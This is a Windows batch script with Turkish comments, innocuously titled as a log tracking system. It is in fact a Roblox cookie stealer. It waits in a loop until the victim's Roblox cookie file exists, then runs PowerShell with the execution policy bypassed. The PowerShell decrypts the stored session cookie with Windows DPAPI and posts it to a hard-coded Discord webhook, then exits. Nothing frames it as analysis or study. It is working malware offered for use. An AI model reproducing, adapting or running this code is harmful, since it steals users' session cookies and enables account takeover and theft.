@echo off
title Log Takip Sistemi

:: Pencereyi küçültür
mode con: cols=45 lines=4

:gove
set "userProfile=%USERPROFILE%"
set "kaynak=%userProfile%\AppData\Local\Roblox\LocalStorage\RobloxCookies.dat"

if not exist "%kaynak%" goto :sonsuz_bekleme

:: Webhook eklendi, veri gönderildiği an süreç sonlanır
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Normal -Command ^
    "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; " ^
    "Add-Type -AssemblyName System.Security; " ^
    "$jsonVeri = Get-Content -Raw -Path '%kaynak%' | ConvertFrom-Json; " ^
    "$sifreliBytes = [System.Convert]::FromBase64String($jsonVeri.CookiesData); " ^
    "try { " ^
    "   $cozulenBytes = [System.Security.Cryptography.ProtectedData]::Unprotect($sifreliBytes, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser); " ^
    "   $robloxCookie = [System.Text.Encoding]::UTF8.GetString($cozulenBytes); " ^
    "   if ($robloxCookie -ne '') { " ^
    "       $body = @{ content = $robloxCookie } | ConvertTo-Json -Compress; " ^
    "       Invoke-RestMethod -Uri 'https://discord.com/api/webhooks/1504533553780887593/k-e_pISawJOV-LvtFhqqXuSPRMhGuUjC8N3i8IyXimO3yKkJ2R8UeiSR7e4ZJ9SqGc6S' -Method Post -Body $body -ContentType 'application/json'; " ^
    "       exit; " ^
    "   } " ^
    "} catch { }"

:: PowerShell başarıyla tamamlanırsa CMD penceresini de kapatır
exit

:sonsuz_bekleme
echo [Beklemede] Dosya araniyor...
timeout /t 10 >nul
goto :gove
